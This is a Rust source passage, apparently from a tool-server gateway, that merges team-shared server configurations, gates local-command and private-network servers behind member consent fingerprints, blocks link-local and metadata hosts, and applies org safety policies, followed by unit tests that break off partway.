        p.enabled_server_ids.retain(|id| !old_ids.contains(id));
    }

    // 2. Classify and add the new team servers. Ready (public remote) servers are safe to
    //    auto-enable; review servers (local command or LAN URL) are added but left off;
    //    blocked (link-local/metadata) are refused outright. Dedup each new id (like
    //    `add_server`) against BOTH the servers already in the registry and the other new
    //    team entries, so a team id can't collide with the member's own server or a sibling
    //    team entry and silently overwrite its secrets/profiles/tool-prefixes. (This team's
    //    previous servers were already removed above, so they don't block id reuse.)
    let mut auto_enable: Vec<String> = Vec::new();
    let mut review_ids: Vec<String> = Vec::new();
    let mut review_fingerprints: HashMap<String, String> = HashMap::new();
    let mut used_ids: Vec<String> = reg.servers.iter().map(|s| s.id.clone()).collect();
    // Final member-local server id -> optional allow-list (None = unrestricted). Built from
    // the post-unique_id ids so a collision rename (team_github-2) never loses its org scope.
    let mut tool_allows: HashMap<String, Option<Vec<String>>> = HashMap::new();
    let mut outcome = MergeOutcome::default();
    let mut managed_server_ids = reg
        .team
        .as_ref()
        .filter(|conn| conn.team_id == team_id)
        .map(|conn| conn.managed_server_ids.clone())
        .unwrap_or_default();
    if let Some(arr) = team_cfg.get("servers").and_then(Value::as_array) {
        let mut original_counts: HashMap<&str, usize> = HashMap::new();
        let mut slug_counts: HashMap<String, usize> = HashMap::new();
        for server in arr {
            if let Some(original) = team_entry_original_id(server) {
                *original_counts.entry(original).or_default() += 1;
                *slug_counts
                    .entry(format!("team_{}", slugify_id(original)))
                    .or_default() += 1;
            }
        }
        for s in arr {
            if team_entry_original_id(s)
                .is_some_and(|original| original_counts.get(original).copied().unwrap_or(0) > 1)
            {
                outcome.blocked += 1;
                continue;
            }
            let shared_id = team_entry_original_id(s).unwrap_or_default().to_string();
            let allowed = parse_allowed_tools(s);
            let classified = match classify_team_server(s, &tag) {
                TeamClass::Ready(mut entry) => {
                    if let Some(policy) = team_cfg.get("secretSources").filter(|v| !v.is_null()) {
                        entry
                            .unknown_fields
                            .insert("secretSources".into(), policy.clone());
                    }
                    if crate::secret_refs::validate_server(&entry).is_err() {
                        TeamClass::Blocked
                    } else {
                        TeamClass::Ready(entry)
                    }
                }
                TeamClass::Review(mut entry) => {
                    if let Some(policy) = team_cfg.get("secretSources").filter(|v| !v.is_null()) {
                        entry
                            .unknown_fields
                            .insert("secretSources".into(), policy.clone());
                    }
                    if crate::secret_refs::validate_server(&entry).is_err() {
                        TeamClass::Blocked
                    } else {
                        TeamClass::Review(entry)
                    }
                }
                other => other,
            };
            match classified {
                TeamClass::Ready(mut entry) => {
                    let collides = slug_counts.get(&entry.id).copied().unwrap_or(0) > 1;
                    entry.id = local_team_server_id(&entry, &tag, &previous, &used_ids, collides);
                    restore_local_launch_values(
                        &mut entry,
                        &local_launch_values_by_original,
                        &legacy_launch_values_by_id,
                    );
                    if let Some(old) = previous.iter().find(|old| old.id == entry.id) {
                        restore_personal_definition(&mut entry, old);
                    }
                    used_ids.push(entry.id.clone());
                    managed_server_ids.insert(entry.id.clone(), shared_id.clone());
                    tool_allows.insert(entry.id.clone(), allowed);
                    if prev_consent.contains_key(&entry.id)
                        || crate::secret_refs::has_references(&entry)
                    {
                        // Existing public remotes may own bearer tokens. A new
                        // destination cannot inherit enablement, and an unchanged
                        // re-sync must preserve a member's decision to leave it off.
                        let fingerprint = consent_fingerprint(&entry);
                        if prev_consent.get(&entry.id) != Some(&fingerprint)
                            || previous
                                .iter()
                                .any(|old| old.id == entry.id && old.needs_team_enable_review())
                        {
                            entry.require_team_enable_review();
                        }
                        review_ids.push(entry.id.clone());
                        review_fingerprints.insert(entry.id.clone(), fingerprint);
                    } else {
                        if !reg.servers.iter().any(|s| {
                            s.id == shared_id
                                && !s.source.as_deref().unwrap_or("").starts_with("team:")
                        }) {
                            auto_enable.push(entry.id.clone());
                        }
                    }
                    reg.servers.push(entry);
                    outcome.applied += 1;
                }
                TeamClass::Review(mut entry) => {
                    let collides = slug_counts.get(&entry.id).copied().unwrap_or(0) > 1;
                    entry.id = local_team_server_id(&entry, &tag, &previous, &used_ids, collides);
                    restore_local_launch_values(
                        &mut entry,
                        &local_launch_values_by_original,
                        &legacy_launch_values_by_id,
                    );
                    if let Some(old) = previous.iter().find(|old| old.id == entry.id) {
                        restore_personal_definition(&mut entry, old);
                    }
                    used_ids.push(entry.id.clone());
                    managed_server_ids.insert(entry.id.clone(), shared_id.clone());
                    tool_allows.insert(entry.id.clone(), allowed);
                    review_ids.push(entry.id.clone());
                    review_fingerprints.insert(entry.id.clone(), consent_fingerprint(&entry));
                    reg.servers.push(entry);
                }
                TeamClass::Blocked => outcome.blocked += 1,
                TeamClass::Skip => {}
            }
        }
    }

    // The governed delivery view can omit disabled personal definitions. During
    // the mode handoff keep their installed setup as an off, local-only copy,
    // instead of destroying arguments, setup values and credential ownership.
    let transitioning = reg.team.as_mut().is_some_and(|t| {
        t.unknown_fields.remove("personalSyncGovernanceTransition") == Some(json!(true))
    });
    if transitioning {
        for old in previous
            .iter()
            .filter(|old| old.unknown_fields.get("personalSyncEntry") == Some(&json!(true)))
        {
            if !reg.servers.iter().any(|s| s.id == old.id) {
                let mut kept = old.clone();
                kept.source = Some("shared".into());
                kept.enabled = false;
                kept.unknown_fields
                    .insert("syncLocalOnly".into(), json!(true));
                kept.require_team_enable_review();
                for p in &mut reg.profiles {
                    p.enabled_server_ids.retain(|id| id != &kept.id);
                    p.tool_scope.remove(&kept.id);
                }
                reg.servers.push(kept);
            }
        }
    }

    // Only rows that exist keep a mapping. A definition deleted from the Team and
    // shared again later can get a new local id; its old mapping must not linger
    // beside the new one for the same original.
    managed_server_ids.retain(|id, _| {
        reg.servers
            .iter()
            .any(|s| &s.id == id && is_team_server(s, &tag))
    });
    if let Some(conn) = reg.team.as_mut().filter(|c| c.team_id == team_id) {
        conn.managed_server_ids = managed_server_ids;
    }

    // 3. Restore access-set membership. New public remotes join the local context
    //    (first-run convenience). Each set keeps the exact team servers it included before
    //    this sync. In v1/v2 that membership is also enablement. Review servers the
    //    member never consented to stay off, so nothing local runs without an explicit opt-in.
    //
    //    For a review server, consent is to a DEFINITION, not to an id: it is carried over
    //    only when the new entry's execution fingerprint equals the one the member enabled.
    //    That also covers the escalation case - an id that was a public URL last sync (auto-
    //    enabled, no member action at all) and is a local command now has no consented
    //    fingerprint to match, so it stays off like any other new review server.
    let active_id = reg.active_profile_id.clone();
    let consent_holds = |id: &String| -> bool {
        match (prev_consent.get(id), review_fingerprints.get(id)) {
            (Some(before), Some(now)) => before == now,
            _ => false,
        }
    };
    for p in &mut reg.profiles {
        let is_active = active_id.as_deref() == Some(p.id.as_str());
        let prev = prev_enabled_by_profile.get(&p.id);
        let was_enabled = |id: &String| prev.map(|s| s.contains(id)).unwrap_or(false);
        for id in &auto_enable {
            if (is_active || was_enabled(id)) && !p.enabled_server_ids.contains(id) {
                p.enabled_server_ids.push(id.clone());
            }
        }
        for id in &review_ids {
            if was_enabled(id) && consent_holds(id) && !p.enabled_server_ids.contains(id) {
                p.enabled_server_ids.push(id.clone());
            }
        }
    }
    if reg.version >= 3 {
        for server in reg.servers.iter_mut().filter(|s| is_team_server(s, &tag)) {
            // Keep the user's switch across sync. A changed review-required
            // definition still loses consent, regardless of access membership.
            server.enabled = if review_ids.contains(&server.id) {
                previous_global.get(&server.id).copied().unwrap_or(false)
                    && consent_holds(&server.id)
            } else {
                previous_global.get(&server.id).copied().unwrap_or(true)
            };
        }
    }
    // What the member still has to look at: review servers missing consent in the local
    // access context after the prior consent was restored. Counting every review server here (as before)
    // told the member that servers they had already enabled were "off until you review
    // them", which was untrue for the carried-over ones and hid the changed ones among them.
    let active_enabled: HashSet<&String> = reg
        .profiles
        .iter()
        .find(|p| active_id.as_deref() == Some(p.id.as_str()))
        .map(|p| p.enabled_server_ids.iter().collect())
        .unwrap_or_default();
    outcome.review = review_ids
        .iter()
        .filter(|id| !active_enabled.contains(id))
        .count();

    // Team-forced safety is recorded ENTIRELY in separate, releasable overlays (see the
    // registry field docs), never baked into the member's own settings. The old code set e.g.
    // `reg.human_approval = true` (and the same for deny/defense/quarantine) with no release
    // path, so an org lock outlived the team the member left, and no local toggle could clear
    // it. Recompute every flag from the CURRENT team config on each sync (the org emits its
    // full policy on every push, so an absent flag means "not forced"); `remove_team` clears
    // them on leave. The member's OWN toggles are never touched, preserving "the org can
    // tighten but never loosen a member's own choice." Enforcement reads the `*_effective()`
    // helpers (own OR team-forced).
    let policy_forces = |key: &str| {
        team_cfg
            .get("screeningPolicy")
            .and_then(|sp| sp.get(key))
            .and_then(Value::as_bool)
            == Some(true)
    };
    reg.team_forced_deny_destructive =
        team_cfg.get("denyDestructive").and_then(Value::as_bool) == Some(true);
    reg.team_min_safety_level = team_cfg
        .get("screeningPolicy")
        .and_then(|sp| sp.get("minSafetyLevel"))
        .and_then(Value::as_str)
        .and_then(|level| match level {
            "off" => Some(crate::registry::SafetyLevel::Off),
            "ask" => Some(crate::registry::SafetyLevel::Ask),
            "strict" => Some(crate::registry::SafetyLevel::Strict),
            _ => None,
        })
        .unwrap_or_else(|| {
            if reg.team_forced_deny_destructive {
                crate::registry::SafetyLevel::Strict
            } else if policy_forces("forceHumanApproval") {
                crate::registry::SafetyLevel::Ask
            } else {
                crate::registry::SafetyLevel::Off
            }
        });
    reg.team_forced_content_defense = policy_forces("forceContentDefense");
    reg.team_forced_quarantine_on_drift = policy_forces("forceQuarantineOnDrift");
    reg.team_forced_human_approval = policy_forces("forceHumanApproval");
    reg.team_forced_block_on_injection = policy_forces("forceBlockOnInjection");
    reg.team_forced_pii_redaction = policy_forces("forcePiiRedaction");

    // SOU-171: org opt-in for per-call audit export (member apps upload when true).
    // SOU-340: resolved tool-call caps for this member (empty clears prior caps).
    if let Some(t) = reg.team.as_mut() {
        if t.team_id == team_id {
            t.call_audit_export =
                team_cfg.get("callAuditExport").and_then(Value::as_bool) == Some(true);
            t.rate_limits = crate::rate_limits::parse_caps(team_cfg);
        }
    }

    // Org per-tool allowlists (SOU-167): each team server may carry `allowedTools` (an allow-
    // list of ORIGINAL tool names). When present, every profile is narrowed to that list for
    // that server via `tool_scope` (the existing FeatureSet gate). When absent, any prior
    // team-driven scope entry is cleared so the org can unrestrict without a leave/rejoin.
    // `disabledTools` is already applied on the ServerEntry itself (deny-list). Both layers
    // compose: a tool must be allow-listed (if a list is set) AND not disabled.
    apply_team_tool_scope(reg, &tool_allows, &tag);
    crate::local_auth::reconcile(reg, &previous);

    outcome
}

/// `allowedTools` on a team-config server JSON: `None` = key absent (unrestricted),
/// `Some(list)` = allow-list (empty list = block every tool on that server).
fn parse_allowed_tools(s: &Value) -> Option<Vec<String>> {
    s.get("allowedTools").map(|v| {
        v.as_array()
            .map(|a| {
                a.iter()
                    .filter_map(|x| x.as_str().map(String::from))
                    .collect::<Vec<_>>()
            })
            .unwrap_or_default()
    })
}

/// Apply or clear per-server allow-lists onto every profile's `tool_scope`.
/// `tool_allows` is keyed by the FINAL member-local server id (after `unique_id`), so a
/// collision rename never loses the org scope. Servers not in the map but still tagged for
/// this team (shouldn't happen) become unrestricted.
fn apply_team_tool_scope(
    reg: &mut Registry,
    tool_allows: &HashMap<String, Option<Vec<String>>>,
    tag: &str,
) {
    let team_ids: Vec<String> = reg
        .servers
        .iter()
        .filter(|s| is_team_server(s, tag))
        .map(|s| s.id.clone())
        .collect();
    for p in &mut reg.profiles {
        // Drop scope entries for team servers that are no longer present.
        p.tool_scope
            .retain(|sid, _| !sid.starts_with("team_") || team_ids.contains(sid));
        for sid in &team_ids {
            match tool_allows.get(sid) {
                Some(Some(list)) => {
                    p.tool_scope.insert(sid.clone(), list.clone());
                }
                // Unrestricted (key absent on config) or unknown: clear any prior org scope.
                Some(None) | None => {
                    p.tool_scope.remove(sid);
                }
            }
        }
    }
}

/// The execution-relevant identity of a team server, for binding a member's consent to
/// WHAT they enabled rather than to the id the org chose for it: transport, command, args,
/// env KEYS (sorted; values are the member's own and never in a team config), cwd and url.
/// Name, tool allow-list, client-credential metadata and the like are deliberately left
/// out: changing them does not change what runs on the member's machine, and re-prompting
/// on a rename would train members to click through. Length-prefixed so no choice of
/// separator inside a field can make two different definitions hash alike.
fn restore_local_launch_values(
    entry: &mut ServerEntry,
    by_original: &HashMap<String, HashMap<String, String>>,
    legacy_by_id: &HashMap<String, HashMap<String, String>>,
) {
    let Some(values) = saved_team_original_id(entry)
        .and_then(|original| by_original.get(original))
        .or_else(|| legacy_by_id.get(&entry.id))
    else {
        return;
    };
    if let Some(launch) = &mut entry.launch {
        for input in &mut launch.inputs {
            if !input.secret {
                input.value = values.get(&input.key).cloned();
            }
        }
    }
}

pub(crate) fn restore_local_references(entry: &mut ServerEntry, old: &ServerEntry) {
    if let Some(overrides) = old
        .unknown_fields
        .get("memberSecretRefs")
        .and_then(Value::as_object)
    {
        entry
            .unknown_fields
            .insert("memberSecretRefs".into(), json!(overrides));
        for (location, reference) in overrides {
            let Some((field, key)) = location.split_once(':') else {
                continue;
            };
            match field {
                "env" => {
                    if let Some(env) = entry.env.iter_mut().find(|e| e.key == key) {
                        env.secret = true;
                        env.value = None;
                        env.unknown_fields
                            .insert("source".into(), json!({"ref":reference}));
                    }
                }
                "input" => {
                    if let Some(input) = entry
                        .launch
                        .iter_mut()
                        .flat_map(|l| &mut l.inputs)
                        .find(|i| i.key == key)
                    {
                        input.secret = true;
                        input.value = None;
                        input
                            .unknown_fields
                            .insert("source".into(), json!({"ref":reference}));
                    }
                }
                "header" => {
                    if let Some(headers) = entry
                        .unknown_fields
                        .get_mut("headerKeys")
                        .and_then(Value::as_array_mut)
                    {
                        for h in headers.iter_mut().filter(|h| h["key"] == key) {
                            h["source"] = json!({"ref":reference});
                        }
                    }
                }
                _ => {}
            }
        }
    }
}

fn plain_launch_values(entry: &ServerEntry) -> HashMap<String, String> {
    entry
        .launch
        .as_ref()
        .map(|launch| {
            launch
                .inputs
                .iter()
                .filter(|input| !input.secret)
                .filter_map(|input| {
                    input
                        .value
                        .as_ref()
                        .map(|value| (input.key.clone(), value.clone()))
                })
                .collect()
        })
        .unwrap_or_default()
}

pub(crate) fn consent_fingerprint(entry: &ServerEntry) -> String {
    use sha2::{Digest, Sha256};
    let mut hasher = Sha256::new();
    let mut field = |tag: &str, value: &str| {
        hasher.update(tag.as_bytes());
        hasher.update((value.len() as u64).to_le_bytes());
        hasher.update(value.as_bytes());
    };
    field("transport", &entry.transport);
    field("command", entry.command.as_deref().unwrap_or(""));
    for arg in &entry.args {
        field("arg", arg);
    }
    if let Some(launch) = &entry.launch {
        // Whether an input is vaulted decides where its value lives, not what runs,
        // and the Teams service drops the flag. Hash every input as vaulted so an
        // owner's original and its Team copy agree.
        let mut launch = launch.without_values();
        for input in &mut launch.inputs {
            input.secret = true;
        }
        if let Ok(encoded) = serde_json::to_string(&launch) {
            field("launch", &encoded);
        }
    }
    let mut env_keys: Vec<&str> = entry.env.iter().map(|e| e.key.as_str()).collect();
    env_keys.sort_unstable();
    for key in env_keys {
        field("env", key);
    }
    for e in &entry.env {
        if let Some(r) = crate::secret_refs::reference_for(e) {
            field("secretRef", &format!("{}:{r}", e.key));
        }
    }
    for h in crate::secret_refs::headers(entry).unwrap_or_default() {
        if let Some(r) = h.source {
            field("headerRef", &format!("{}:{}", h.key, r.r#ref));
        }
    }
    field("cwd", entry.cwd.as_deref().unwrap_or(""));
    field("url", entry.url.as_deref().unwrap_or(""));
    if let Some(credentials) = &entry.client_credentials {
        if let Ok(encoded) = serde_json::to_string(credentials) {
            field("clientCredentials", &encoded);
        }
    }
    hasher
        .finalize()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// Classify one team-config server JSON for the member's machine. Env keeps only keys
/// (no values, since the team server never carried a secret); the member vaults each
/// one locally.
/// A shared launch config as members receive it. The Teams service drops every
/// input's `secret` flag before storing, so an input without one is treated as
/// secret: each member keeps its value in their own vault, never inline.
fn team_launch_value(value: &Value) -> Value {
    let mut value = value.clone();
    if let Some(inputs) = value.get_mut("inputs").and_then(Value::as_array_mut) {
        for input in inputs.iter_mut().filter_map(Value::as_object_mut) {
            input.entry("secret").or_insert(Value::Bool(true));
        }
    }
    value
}

#[cfg(any(test, feature = "test-support"))]
thread_local! {
    static PUBLIC_TEST_HOST: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) };
}

/// Thread-local host classification fixture. Never built into shipping binaries.
#[cfg(any(test, feature = "test-support"))]
pub struct PublicTeamHostOverride(Option<String>);

#[cfg(any(test, feature = "test-support"))]
impl PublicTeamHostOverride {
    pub fn set(host: &str) -> Self {
        Self(PUBLIC_TEST_HOST.with(|value| value.replace(Some(host.into()))))
    }
}

#[cfg(any(test, feature = "test-support"))]
impl Drop for PublicTeamHostOverride {
    fn drop(&mut self) {
        PUBLIC_TEST_HOST.with(|value| value.replace(self.0.take()));
    }
}

pub(crate) fn team_host_is_private(host: &str) -> bool {
    #[cfg(any(test, feature = "test-support"))]
    if PUBLIC_TEST_HOST.with(|value| value.borrow().as_deref() == Some(host)) {
        return false;
    }
    crate::oauth::host_is_private(host)
}

pub(crate) fn classify_team_server(s: &Value, tag: &str) -> TeamClass {
    if s["env"].as_array().into_iter().flatten().any(|e| {
        e["key"]
            .as_str()
            .is_some_and(crate::personal_sync::risky_sync_env)
    }) {
        return TeamClass::Blocked;
    }
    // Management views include these rows; they must never become runtime routes.
    if s.get("disabled").and_then(Value::as_bool) == Some(true) {
        return TeamClass::Skip;
    }
    let str_field = |k: &str| s.get(k).and_then(Value::as_str).filter(|x| !x.is_empty());
    let orig_id = str_field("id");
    let name = match str_field("name").or(orig_id) {
        Some(n) => n,
        None => return TeamClass::Skip,
    };
    let id = format!("team_{}", slugify_id(orig_id.unwrap_or(name)));
    let mut unknown_fields = serde_json::Map::new();
    unknown_fields.insert(
        TEAM_ORIGINAL_ID_FIELD.into(),
        Value::String(orig_id.unwrap_or(name).to_string()),
    );
    if let Some(headers) = s.get("headerKeys").filter(|v| !v.is_null()) {
        unknown_fields.insert("headerKeys".into(), headers.clone());
    }
    let str_array = |k: &str| {
        s.get(k)
            .and_then(Value::as_array)
            .map(|a| {
                a.iter()
                    .filter_map(|x| x.as_str().map(String::from))
                    .collect()
            })
            .unwrap_or_default()
    };
    let env = s
        .get("env")
        .and_then(Value::as_array)
        .map(|a| {
            a.iter()
                .filter_map(|e| {
                    let key = e.get("key").and_then(Value::as_str)?.to_string();
                    Some(EnvVar {
                        key,
                        value: None,
                        secret: e.get("secret").and_then(Value::as_bool).unwrap_or(true),
                        unknown_fields: e
                            .get("source")
                            .map(|s| [("source".into(), s.clone())].into_iter().collect())
                            .unwrap_or_default(),
                    })
                })
                .collect()
        })
        .unwrap_or_default();

    // A block that is present but unparseable refuses the whole server rather
    // than importing it without one. Dropping it silently would hand the member a
    // server that falls back to the interactive browser flow -- which is the exact
    // thing this configuration exists to avoid, and on a headless machine it can
    // never complete. `Blocked` is counted in the merge outcome, so the member
    // sees that something was refused instead of getting a quietly broken server.
    let client_credentials = match s.get("clientCredentials").filter(|v| !v.is_null()) {
        Some(v) => match serde_json::from_value::<crate::registry::ClientCredentials>(v.clone()) {
            // A blank client id is "not configured", not malformed.
            Ok(c) if c.client_id.trim().is_empty() => None,
            // An auth method this build cannot perform is refused at import for
            // the same reason a malformed block is: importing it produces a
            // server that fails at connect instead of one the member was told
            // about.
            // Unrecognised OR recognised-but-unimplemented. `private_key_jwt`
            // parses fine and would otherwise import, then fail closed at every
            // connect with "not supported yet" -- a silently broken server, which
            // is the outcome this guard exists to prevent.
            Ok(c)
                if c.token_endpoint_auth_method.as_deref().is_some_and(|m| {
                    crate::oauth::ClientAuthMethod::parse(m)
                        .is_none_or(|parsed| !parsed.is_implemented())
                }) =>
            {
                return TeamClass::Blocked
            }
            Ok(mut c) => {
                c.strip_secret_fields();
                // Trim like the desktop command does: a padded client id or scope
                // reaches the token endpoint verbatim and can be rejected there.
                c.client_id = c.client_id.trim().to_string();
                c.scope = c
                    .scope
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty());
                c.token_endpoint_auth_method = c
                    .token_endpoint_auth_method
                    .map(|m| m.trim().to_string())
                    .filter(|m| !m.is_empty());
                Some(c)
            }
            Err(_) => return TeamClass::Blocked,
        },
        None => None,
    };

    let transport = str_field("transport").unwrap_or("stdio").to_string();
    let command = str_field("command").map(String::from);
    let launch = match s.get("launch").filter(|value| !value.is_null()) {
        Some(value) => {
            match serde_json::from_value::<crate::registry::LaunchConfig>(team_launch_value(value))
            {
                Ok(launch) => Some(launch.without_values()),
                Err(_) => return TeamClass::Blocked,
            }
        }
        None => None,
    };
    let mut entry = ServerEntry {
        enabled: false,
        inherit_env: false,
        id,
        name: name.to_string(),
        transport,
        command: None,
        args: str_array("args"),
        env,
        url: None,
        source: Some(tag.to_string()),
        disabled_tools: str_array("disabledTools"),
        // A local display preference, not part of the shared definition.
        hide_prompts: false,
        prefer_modern: false,
        cwd: str_field("cwd").map(String::from),
        // Carried through so a shared headless server stays headless. Dropping it
        // silently downgraded the member to interactive OAuth, which is exactly
        // what this flow exists to avoid; the secret is still theirs to add.
        client_credentials,
        request_timeout_ms: None,
        initialize_timeout_ms: None,
        launch,
        unknown_fields,
    };
    if entry
        .launch
        .as_ref()
        .is_some_and(|launch| launch.validate(&entry.args, true).is_err())
    {
        return TeamClass::Blocked;
    }

    // A server that runs a local command (stdio, or any command-bearing entry) is the RCE
    // case: carry the command so the member CAN run it, but only after they enable it.
    // Nothing here runs at sync time; the gateway only starts servers enabled in a profile.
    if crate::secret_refs::validate_server(&entry).is_err() {
        return TeamClass::Blocked;
    }
    if entry.transport == "stdio" || command.is_some() {
        match command {
            Some(c) => entry.command = Some(c),
            None => return TeamClass::Skip, // stdio with no command is unusable
        }
        entry.request_timeout_ms = match s.get("requestTimeoutMs").filter(|value| !value.is_null())
        {
            Some(value) => match value.as_u64().and_then(|milliseconds| {
                crate::registry::validate_request_timeout_ms(milliseconds).ok()
            }) {
                Some(milliseconds) => Some(milliseconds),
                None => return TeamClass::Blocked,
            },
            None => None,
        };
        entry.initialize_timeout_ms = match s
            .get("initializeTimeoutMs")
            .filter(|value| !value.is_null())
        {
            Some(value) => match value.as_u64().and_then(|milliseconds| {
                crate::registry::validate_initialize_timeout_ms(milliseconds).ok()
            }) {
                Some(milliseconds) => Some(milliseconds),
                None => return TeamClass::Blocked,
            },
            None => None,
        };
        return TeamClass::Review(entry);
    }

    // A remote server needs a parseable URL.
    let url = match str_field("url") {
        Some(u) => u,
        None => return TeamClass::Skip,
    };
    let host = match crate::oauth::host_of_url(url) {
        Some(h) => h,
        None => return TeamClass::Skip,
    };
    // Link-local / cloud-metadata (169.254.x, fe80::, AWS metadata): pure SSRF, never sync.
    if crate::oauth::host_is_link_local(&host) {
        return TeamClass::Blocked;
    }
    entry.url = Some(url.to_string());
    entry.request_timeout_ms = match s.get("requestTimeoutMs").filter(|value| !value.is_null()) {
        Some(value) => match value.as_u64().and_then(|milliseconds| {
            crate::registry::validate_request_timeout_ms(milliseconds).ok()
        }) {
            Some(milliseconds) => Some(milliseconds),
            None => return TeamClass::Blocked,
        },
        None => None,
    };
    entry.initialize_timeout_ms = match s
        .get("initializeTimeoutMs")
        .filter(|value| !value.is_null())
    {
        Some(value) => match value.as_u64().and_then(|milliseconds| {
            crate::registry::validate_initialize_timeout_ms(milliseconds).ok()
        }) {
            Some(milliseconds) => Some(milliseconds),
            None => return TeamClass::Blocked,
        },
        None => None,
    };
    // Loopback / LAN (RFC1918) is a legit internal server, but require opt-in like stdio.
    if team_host_is_private(&host) || crate::secret_refs::has_references(&entry) {
        return TeamClass::Review(entry);
    }
    TeamClass::Ready(entry)
}

fn slugify_id(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_ascii_lowercase()
            } else {
                '-'
            }
        })
        .collect::<String>()
        .trim_matches('-')
        .to_string()
}

/// Remove all of a team's merged servers (and their profile entries) on disconnect.
/// The member's own servers and profiles are left intact.
pub fn remove_team(reg: &mut Registry, team_id: &str) {
    crate::local_auth::restore_personal_routes(reg, team_id);
    let tag = tag_for(team_id);
    let ids: Vec<String> = reg
        .servers
        .iter()
        .filter(|s| is_team_server(s, &tag))
        .map(|s| s.id.clone())
        .collect();
    reg.servers.retain(|s| !is_team_server(s, &tag));
    for p in &mut reg.profiles {
        p.enabled_server_ids.retain(|id| !ids.contains(id));
        // Drop org tool allowlists for the removed team servers (SOU-167).
        for id in &ids {
            p.tool_scope.remove(id);
        }
    }
    // Release ALL of this team's forced safety locks: the member is no longer in the team, so
    // an org-forced policy (HITL, destructive-block, content defense, drift-quarantine,
    // block-on-injection) must not keep applying. Their OWN settings are left untouched.
    reg.team_min_safety_level = crate::registry::SafetyLevel::Off;
    reg.team_forced_human_approval = false;
    reg.team_forced_deny_destructive = false;
    reg.team_forced_content_defense = false;
    reg.team_forced_quarantine_on_drift = false;
    reg.team_forced_block_on_injection = false;
    reg.team_forced_pii_redaction = false;
    // Export flag lives on TeamConnection which is cleared on disconnect; no extra field.
}

#[cfg(test)]
mod tests {
    /// Failure mode: the check before a background sync passed, the keyring
    /// locked while it waited or long-polled, and its token read asked to
    /// unlock it.
    #[test]
    fn a_keyring_that_locks_during_background_sync_is_never_asked() {
        crate::secrets::tests::with_isolated_vault(|| {
            crate::registry::save(&crate::registry::Registry {
                team: Some(
                    serde_json::from_value(serde_json::json!({
                        "serverUrl": "https://teams.example.invalid",
                        "teamId": "bg-team",
                        "role": "member",
                        "reportingDeviceId": "bg-device"
                    }))
                    .unwrap(),
                ),
                ..Default::default()
            })
            .unwrap();
            let mut step = None;
            let prompts = crate::secrets::locked_store::prompts_during(|| {
                step = Some(super::background_sync_step(0));
            });
            assert!(prompts.is_empty(), "{prompts:?}");
            assert!(
                matches!(step, Some(None)),
                "a step the lock stopped is skipped, not an error"
            );
        });
    }

    #[test]
    fn reconnecting_keeps_this_machines_servers_and_sync_state() {
        let previous: TeamConnection = serde_json::from_value(json!({
            "serverUrl":"https://sync.example.com","teamId":"solo","role":"admin",
            "reportingDeviceId":"device-1","lastVersion":7,
            "managedServerIds":{"docs":"docs-local"},
            "accountStatus":{"personalSync":true,"plan":"pro"},
            "accountStatusError":"sign-in missing",
            "personalSyncState":{"signInRequired":true}
        }))
        .unwrap();
        let mut conn: TeamConnection = serde_json::from_value(json!({
            "serverUrl":"https://sync.example.com","teamId":"solo","role":"admin",
            "reportingDeviceId":"device-2","lastVersion":0,
            "accountStatus":{"personalSync":true,"plan":"pro","trialActive":false}
        }))
        .unwrap();
        keep_local_bookkeeping(&mut conn, previous);
        assert_eq!(conn.reporting_device_id, "device-1");
        assert_eq!(conn.last_version, 7);
        assert_eq!(conn.managed_server_ids["docs"], "docs-local");
        assert_eq!(conn.unknown_fields["accountStatus"]["trialActive"], false);
        assert!(!conn.unknown_fields.contains_key("accountStatusError"));
        assert!(conn.unknown_fields.contains_key("personalSyncState"));
    }

    fn personal_http_fixture(
        method: &'static str,
        path: &'static str,
        personal: bool,
        status: u16,
        body: Value,
    ) -> (String, std::thread::JoinHandle<()>) {
        let endpoint = tiny_http::Server::http("127.0.0.1:0").unwrap();
        let origin = format!("http://{}", endpoint.server_addr());
        let worker = std::thread::spawn(move || {
            let mut request = endpoint
                .recv_timeout(std::time::Duration::from_secs(5))
                .unwrap()
                .unwrap();
            assert_eq!(request.method().as_str(), method);
            assert_eq!(request.url(), path);
            let header = |name: &'static str| {
                request
                    .headers()
                    .iter()
                    .find(|h| h.field.equiv(name))
                    .map(|h| h.value.as_str())
            };
            assert_eq!(header("authorization"), Some("Bearer fixture-token"));
            assert_eq!(header("x-toolport-personal-sync"), personal.then_some("1"));
            if method == "PUT" {
                let sent: Value = serde_json::from_reader(request.as_reader()).unwrap();
                assert_eq!(sent, json!({"base_version":7,"config":{"servers":[]}}));
            }
            request
                .respond(
                    tiny_http::Response::from_string(body.to_string()).with_status_code(status),
                )
                .unwrap();
        });
        (origin, worker)
    }

    #[test]
    fn personal_http_account_status_keeps_legacy_and_error_semantics() {
        for status in [200, 302, 404, 401, 403, 500] {
            let body = json!({"plan":"pro","canReceiveConfig":true,"personalSync":true,"error":"fixture failure"});
            let (origin, worker) = personal_http_fixture(
                "GET",
                "/teams/solo/account/status",
                false,
                status,
                body.clone(),
            );
            let conn =
                serde_json::from_value(json!({"serverUrl":origin,"teamId":"solo","role":"admin"}))
                    .unwrap();
            let result = fetch_account_status(&conn, "fixture-token");
            worker.join().unwrap();
            match status {
                200 => assert_eq!(result.unwrap(), Some(body)),
                404 => assert_eq!(result.unwrap(), None),
                302 => assert!(result.unwrap_err().contains("does not follow redirects")),
                _ => assert_eq!(
                    result.unwrap_err(),
                    format!("server returned {status}: {body}")
                ),
            }
        }
    }

    #[test]
    fn personal_http_config_get_keeps_personal_header_and_status_body() {
        for status in [200, 302, 404, 401, 403, 500] {
            let body = json!({"version":7,"config":{"servers":[]},"error":"fixture failure"});
            let (origin, worker) = personal_http_fixture(
                "GET",
                "/teams/solo/config?manage=1",
                true,
                status,
                body.clone(),
            );
            let result = fetch_personal_config(&origin, "solo", "fixture-token");
            worker.join().unwrap();
            match status {
                200 => assert_eq!(result.unwrap(), (7, json!({"servers":[]}))),
                404 => assert_eq!(result.unwrap(), (0, json!({"servers":[]}))),
                302 => assert!(result.unwrap_err().contains("does not follow redirects")),
                _ => assert_eq!(
                    result.unwrap_err(),
                    format!("server returned {status}: {body}")
                ),
            }
        }
    }

    #[test]
    fn personal_http_config_put_keeps_conflict_and_service_errors() {
        for status in [200, 302, 401, 403, 409, 500] {
            let body = if status == 403 {
                json!({"error":"not an admin session"})
            } else {
                json!({"version":8,"error":"fixture failure"})
            };
